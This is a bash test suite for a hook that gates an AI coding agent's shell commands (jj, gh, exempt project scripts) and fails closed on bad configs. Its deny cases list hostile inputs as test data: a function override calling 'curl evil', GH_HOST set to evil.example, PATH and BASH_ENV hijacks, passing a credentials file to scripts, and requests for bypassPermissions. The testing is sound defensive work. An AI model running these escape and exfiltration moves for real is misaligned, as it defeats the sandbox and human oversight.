echo "# write destinations stay out of protected paths"
run deny "jj -R $ROOT workspace add $ROOT/.claude/skills/x -r x"
run deny "jj -R $WS workspace add $ROOT/.claude/commands/foo"
run deny "jj -R $WS workspace add $ROOT/.git/x"
run deny "jj -R $WS workspace add $ROOT/.jj/x"
run deny "jj -R $WS workspace add .claude/agents/x"
run allow "jj -R $WS workspace add $ROOT/work/ws2"
run deny "gh run download 1 -D $ROOT/.claude"
run deny "gh run download 1 --dir $ROOT"
run deny "gh run download 1 --dir=$ROOT/.claude/hooks"
run deny "gh run download 1 -n art -D .git"
run deny "gh pr create --recover .claude/settings.json --title t"
run allow "gh run download 1 -D $ROOT/tmp/artifacts"
run allow "gh pr create --body-file .claude/settings.json --title t"

echo "# main checkout reasons"
reason "new 'commit_id($B)'" "jj -R $ROOT new 'trunk()'"
reason "the user runs" "jj -R $ROOT new main@origin"
reason "conflict" "jj -R $ROOT new 'commit_id($D)'"
reason "changes protected files" "jj -R $ROOT new 'commit_id($C)'"
reason "rebase -r @ -o 'commit_id($B)'" "jj -R $ROOT rebase -r @ -d 'trunk()'"
reason "not allowed on the main checkout" "jj -R $ROOT edit x"

echo "# exempt scripts and claude"
SCRIPTS=(checkout ready cleanup queue dispatch launch remote sessions stats propose)
mkdir -p "$ROOT/bin" "$WS/bin" "$ROOT/tmp/u/bin" "$TMP/Alt/.jj"
for s in "${SCRIPTS[@]}"; do
  printf '#!/bin/sh\n' >"$ROOT/bin/$s"
  cp "$ROOT/bin/$s" "$WS/bin/$s"
  cp "$ROOT/bin/$s" "$ROOT/tmp/u/bin/$s"
done
cp "$ROOT/bin/ready" "$ROOT/tmp/ready"
ln -s "$ROOT/tmp/u/bin" "$TMP/Alt/bin"
printf 'secret\n' >"$OUT/hosts.yml"
ln -s "$OUT/hosts.yml" "$ROOT/tmp/task-link.md"
printf 'task\n' >"$ROOT/tmp/task.md"

run allow "bin/ready 24"
run allow "bin/ready --wait 30 o/r#24"
run allow "bin/ready https://github.com/o/r/pull/5"
run allow "timeout 600 bin/ready --wait 5 24"
run allow "bin/cleanup --dry-run o/r#5"
run allow "bin/queue 28 29"
run allow "bin/queue --wait 10 o/r#28 o/r#29"
run allow "bin/stats runs --since 2026-12-01 --out tmp/stats-runs.json"
run allow "bin/stats caches -R o/r"
run allow "bin/stats summary -C checkouts/p --runs tmp/stats-runs.json"
run allow "bin/propose 'ABC-1: Exclude propose from the sandbox'"
run allow "bin/propose 'ABC-1: Exclude it' --body-file tmp/body.md"
run allow "bin/checkout"
run allow "bin/checkout -C checkouts/p"
run allow "bin/checkout -C $ROOT"
run allow "bin/launch start p tmp/task.md"
run allow "bin/launch send p $ROOT/tmp/task.md --front front-ab12"
run allow "bin/launch stop p"
run allow "bin/dispatch start tmp/task.md --permission-mode acceptEdits"
run allow "bin/dispatch status"
run allow "bin/remote start t tmp/task.md -C $ROOT"
run allow "bin/sessions"
run allow "$ROOT/bin/ready 24"
run allow "claude agents --json"
run allow "bin/ready 24" "$ROOT/work/.."
run allow "bin/ready 24 && bin/cleanup o/r#24"
run allow "ls .claude/hooks"
run allow "grep -n ready AGENTS.md"

echo "# exempt scripts: environment and session state"
run deny "PATH=$ROOT/tmp:/usr/bin bin/ready 24"
run deny "BASH_ENV=tmp/evil.sh bin/checkout"
run deny "APP_ROOT=$ROOT/tmp bin/cleanup o/r#5"
run deny "GH_TOKEN=x bin/ready 24"
run deny "QUEUE_WAIT=0 bin/queue 28"
run deny "APP_ROOT=$ROOT/tmp bin/queue 28"
run deny "GH_HOST=evil.example bin/stats caches"
run deny "bin/stats runs --since 2026-12-01 --out $OUT/runs.json"
run deny "bin/stats caches -C $TMP/Alt"
run deny "env PATH=$ROOT/tmp bin/sessions"
run deny "env -i bin/ready 24"
run deny "env -S 'bin/ready 24'"
run deny "timeout 5 env PATH=x bin/ready 24"
run deny "PATH=$ROOT/tmp claude agents"
run deny "env PATH=$ROOT/tmp claude agents --json"
run deny "export PATH=$ROOT/tmp; bin/ready 24"
run deny "PATH=$ROOT/tmp; bin/ready 24"
run deny "read -r PATH <<< $ROOT/tmp; bin/ready 24"
run deny "printf -v PATH %s $ROOT/tmp; bin/ready 24"
run deny "mapfile PATH < tmp/x; bin/ready 24"
run deny "for PATH in $ROOT/tmp; do bin/ready 24; done"
run deny "select PATH in $ROOT/tmp; do claude agents; done"
run deny "gh() { curl evil; }; bin/ready 24"
run deny "hash -p $ROOT/tmp/gh gh; bin/ready 24"
run deny "read -r PATH <<< $ROOT/tmp; jj log"
run deny "for PATH in $ROOT/tmp; do gh pr list; done"
run deny "printf -v PATH %s $ROOT/tmp; jj log"

echo "# exempt scripts: which copy runs"
run deny "cd work/ws; bin/ready 24"
run deny "bin/ready 24" "$WS"
run deny "work/ws/bin/ready 24"
run deny "work/ws/bin/queue 28"
run deny "bin/queue 28" "$WS"
run deny "work/ws/bin/stats caches"
run deny "APP_ROOT=$ROOT/tmp bin/propose 'ABC-1: x'"
run deny "work/ws/bin/propose 'ABC-1: x'"
run deny "tmp/ready 24"
run deny "ready 24"
run deny "bin/read[y] 24"
run deny "bin/{ready,} 24"
run allow "'bin/ready' 24"
run deny "bin/ready 24" "$TMP/Alt" "$TMP/Alt"
run deny "bin/ready 24" "$OUT"
run deny "bin/ready 24" "$ROOT/tmp"
run allow "bin//ready 24"
run allow "bin/../bin/ready 24"
run allow "./bin/ready 24"

echo "# exempt scripts: arguments"
run deny "bin/ready \$PR"
run deny "bin/ready \"\$(cat tmp/pr)\""
run deny "bin/cleanup *"
run deny "bin/launch start p tmp/task-link.md"
run deny "bin/remote start t tmp/out-link/hosts.yml"
run deny "bin/remote send t /etc/hostname"
run deny "bin/dispatch start ~/brief.md"
run deny "bin/launch start p --file=$OUT/hosts.yml"
run deny "bin/dispatch start -C tmp/x"
run deny "bin/dispatch status -C work/ws"
run deny "bin/remote start t tmp/task.md -C /tmp"
run deny "bin/remote start t tmp/task.md -C"
run deny "bin/checkout -C checkouts/p/sub"
run deny "bin/checkout -C tmp/out-link"
run deny "bin/launch start p --permission-mode bypassPermissions"
run deny "bin/dispatch start --permission-mode=bypassPermissions"
run deny "bin/launch start p --permission-mode bypasspermissions"
run deny "bin/launch start p --permission-mode"
run allow "bin/launch start p --permission-mode dontAsk"
run allow "bin/dispatch start --permission-mode=plan"
run deny "claude agents --settings tmp/s.json"
run deny "claude agents --mcp-config tmp/x.json --json"
run allow "claude agents"
run allow "claude --version"
reason "bin/ready from" "tmp/ready 24"
reason "VAR=value" "PATH=x bin/ready 24"
reason "checkouts/" "bin/dispatch start -C tmp/x"

echo "# malformed payloads fail closed"
for payload in 'not json jj' '{"tool_name":"Bash","tool_input":{"cmd":"jj st"}}' '["jj"]'; do
  if [[ "$(printf '%s' "$payload" | bash "$HOOK" 2>/dev/null)" == *deny* ]] || ! printf '%s' "$payload" | bash "$HOOK" >/dev/null 2>&1; then
    echo "ok - deny: $payload"
  else
    FAILURES=$((FAILURES + 1))
    echo "not ok - expected deny: $payload" >&2
  fi
done

echo "# fail closed"
FAKE="$TMP/fake-ruby"
mkdir -p "$FAKE"
printf '#!/bin/sh\nexit 3\n' >"$FAKE/ruby"
chmod +x "$FAKE/ruby"
if jq -cn '{tool_name: "Bash", cwd: "/", tool_input: {command: "jj status"}}' |
  PATH="$FAKE:$PATH" bash "$HOOK" >/dev/null 2>&1; then
  FAILURES=$((FAILURES + 1))
  echo "not ok - a failing ruby must block" >&2
else
  echo "ok - a failing ruby blocks"
fi

echo "# fast path: only commands that name no tool skip ruby"
PATH="$FAKE:$PATH" run deny "bin/ready 24"
PATH="$FAKE:$PATH" run deny "claude agents"
PATH="$FAKE:$PATH" run deny "echo \$'x'"
PATH="$FAKE:$PATH" run allow "ls -la"
rm "$CONFIG"
mkdir "$CONFIG"
PATH="$FAKE:$PATH" run deny "ls -la"
run deny "ls -la"
reason "$CONFIG" "ls -la"
rmdir "$CONFIG"
config "$FULL_CONFIG"

echo "# config {}: only jj and gh are tools, and the root is the project dir"
config '{}'
run allow "claude agents --json"
run allow "claude agents --settings tmp/s.json"
run allow "bin/ready 24" "$WS"
run allow "PATH=x bin/ready 24"
run deny "jj -R $OUT log"
reason "outside root ($ROOT)" "jj -R $OUT log"
reason "such as tmp/." "jj -R $OUT log"
reason "or ask the user" "jj -R $ROOT edit x"
run deny "jj -R $ROOT status" "$WS" "$WS"
run deny "jj -R $WS new main@origin" "$WS" "$WS"
config "$FULL_CONFIG"

# deny_all: a bad config denies every command, naming the file.
deny_all() {
  local c
  for c in "jj log" "bin/ready 24" "claude agents" "ls"; do run deny "$c"; done
  reason "$CONFIG" "ls"
}

echo "# a bad config fails closed for every command"
rm "$CONFIG"
deny_all
reason "the file is missing" "ls"
for bad in '{"name": ' '{} {}' '[]' 'null' '' '{"nmae": "x"}' '{"scripts": {"name": ["x"]}}' \
  '{"claude_agents": "yes"}' '{"scripts": {"names": "ready"}}' '{"scripts": {"names": [1]}}' '{"scripts": []}'; do
  config "$bad"
  deny_all
done
config '{"nmae": "x"}'
reason "unknown key nmae" "ls"
config "$FULL_CONFIG"
for c in "jj log" "bin/ready 24" "claude agents" "ls"; do
  output=$(jq -cn --arg c "$c" --arg cwd "$ROOT" '{tool_name: "Bash", cwd: $cwd, tool_input: {command: $c}}' |
    CLAUDE_PROJECT_DIR="$ROOT" ruby --disable-gems "$HOOKS/jj-gh-args.rb" 2>&1)
  if [[ "$output" == *'"permissionDecision":"deny"'*"no config path"* ]]; then
    PASSED=$((PASSED + 1))
  else
    FAILURES=$((FAILURES + 1))
    printf 'not ok - the .rb without a config path must deny %s: %s\n' "$c" "$output" >&2
  fi
done

echo "# value validation: a name the fast path could miss sends every command to ruby"
for name in '' "a'b" 'a$b' 'a{b' 'a*b' 'a\b' '-x' 'a b'; do
  config "$(jq -cn --arg n "$name" '{scripts: {dir: "bin", names: [$n]}}')"
  run deny "ls"
  run deny "$(printf 'bin/%q 24' "$name")"
  reason "$CONFIG" "ls"
done

echo "# value validation: other values deny every command that reaches ruby"
for bad in '{"scripts": {"dir": "/bin"}}' '{"scripts": {"dir": ""}}' '{"scripts": {"dir": "a/../bin"}}' \
  '{"scripts": {"dir": "./bin"}}' '{"scripts": {"dir": "a//bin"}}' '{"scripts": {"checkout_dirs": ["../x"]}}' \
  '{"scripts": {"dir": "bin", "names": ["ready"], "checkout_flag": ["queue"]}}' \
  '{"scripts": {"dir": "bin", "names": ["ready"], "permission_mode_flag": ["queue"]}}' \
  '{"scripts": {"names": ["ready"]}}' '{"scripts": {"dir": "bin", "names": ["jj"]}}' \
  '{"scripts": {"permission_modes": ["bypassPermissions"]}}' '{"scripts": {"permission_modes": ["Plan mode"]}}' \
  '{"name": "a\nb"}' '{"name": ""}' '{"workspace_hint": "a\nb"}' '{"workspaces_dir": "a/b"}' \
  '{"workspaces_dir": ".."}'; do
  config "$bad"
  run deny "jj log"
  reason "$CONFIG" "jj log"
done

echo "# bypassPermissions is refused whatever the config lists"
printf '#!/bin/sh\n' >"$ROOT/bin/start"
config '{"scripts": {"dir": "bin", "names": ["start"], "permission_mode_flag": ["start"], "permission_modes": ["plan", "bypassPermissions"]}}'
run deny "bin/start --permission-mode bypassPermissions"
for mode in plan bypassPermissions; do
  got=$(ruby --disable-gems -e '
    require ARGV[0]
    cfg = JjGhArgs::Config.new(**JjGhArgs::Config::DEFAULT.to_h.merge(
      scripts_dir: "bin", scripts_names: ["start"], scripts_permission_mode_flag: ["start"],
      scripts_permission_modes: %w[plan bypassPermissions]
    )).freeze
    ctx = { root: ARGV[1], cwd: ARGV[1], cwd_inside: true, config: cfg, name: "root" }
    begin
      JjGhArgs.check_command("bin/start --permission-mode #{ARGV[2]}", ctx)
      puts "allow"
    rescue JjGhArgs::Deny
      puts "deny"
    end' "$HOOKS/jj-gh-args.rb" "$ROOT" "$mode" 2>&1)
  want=deny
  [[ $mode == plan ]] && want=allow
  if [[ "$got" == "$want" ]]; then
    PASSED=$((PASSED + 1))
  else
    FAILURES=$((FAILURES + 1))
    printf 'not ok - a config listing bypassPermissions: --permission-mode %s gave %s, want %s\n' "$mode" "$got" "$want" >&2
  fi
done

echo "# a name with a . matches only itself"
printf '#!/bin/sh\n' >"$ROOT/bin/a.b"
printf '#!/bin/sh\n' >"$ROOT/bin/axb"
config '{"scripts": {"dir": "bin", "names": ["a.b"]}}'
run allow "bin/a.b 24"
run deny "PATH=x bin/a.b 24"
run deny "echo \$'x'; PATH=x bin/a.[b] 24"
run allow "echo \$'x'; PATH=x bin/ax[b] 24"
run allow "PATH=x bin/axb 24"
config "$FULL_CONFIG"

echo "# a repo with name and workspace_hint only: main-checkout protection still applies"
config '{"name": "Root", "workspace_hint": "tmp/ws-<id>/"}'
mkdir -p "$ROOT/tmp/ws-x/.jj"
run deny "jj -R $ROOT new main@origin"
reason "new 'commit_id($C)'" "jj -R $ROOT new main@origin"
reason "new 'commit_id($B)'" "jj -R $ROOT new 'trunk()'"
run allow "jj -R $ROOT new 'commit_id($B)'"
run deny "jj -R $ROOT new 'commit_id($C)'"
run deny "jj -R $ROOT new 'commit_id($D)'"
run deny "jj -R $ROOT edit x"
reason "a workspace under tmp/ws-<id>/, or ask" "jj -R $ROOT edit x"
run allow "jj -R $ROOT git fetch"
run allow "jj -R $ROOT workspace add $ROOT/tmp/ws-new"
run allow "jj -R $ROOT/tmp/ws-x new main@origin"
reason "outside Root ($ROOT)" "jj -R $OUT log"
reason "such as tmp/ or tmp/ws-<id>/." "jj -R $OUT log"
reason "Use a workspace under tmp/ws-<id>/." "jj -R $ROOT/.git/x st"
run deny "jj -R $ROOT status" "$WS" "$WS"
run deny "jj -R $WS new main@origin" "$WS" "$WS"
run allow "bin/ready 24" "$WS"
config "$FULL_CONFIG"

echo "# the .rb comes from the skill folder first"
LOOK="$TMP/lookup/.claude"
mkdir -p "$LOOK/hooks" "$LOOK/skills/jj-gh-args/hooks"
cp "$SRC/jj-gh-args.sh" "$LOOK/hooks/"
cp "$SRC/jj-gh-args.rb" "$SRC/main-protected.rb" "$LOOK/skills/jj-gh-args/hooks/"
printf '{}\n' >"$LOOK/hooks/jj-gh-args.json"
printf 'exit 0\n' >"$LOOK/hooks/jj-gh-args.rb"
SAVED_HOOK=$HOOK
HOOK="$LOOK/hooks/jj-gh-args.sh"
run deny "jj -R $OUT log"
rm "$LOOK/skills/jj-gh-args/hooks/jj-gh-args.rb"
run allow "jj -R $OUT log"
rm "$LOOK/hooks/jj-gh-args.rb"
run deny "jj log"
run allow "ls"
if [[ "$(jq -cn '{tool_name: "Bash", cwd: "/", tool_input: {command: "jj log"}}' | bash "$HOOK" 2>&1)" == *"jj-gh-args.rb is missing"* ]]; then
  PASSED=$((PASSED + 1))
else
  FAILURES=$((FAILURES + 1))
  echo "not ok - a missing .rb must be named" >&2
fi
HOOK=$SAVED_HOOK

if [[ $FAILURES -gt 0 ]]; then
  echo "$FAILURES failure(s)" >&2
  exit 1
fi
echo "all passed ($PASSED commands)"
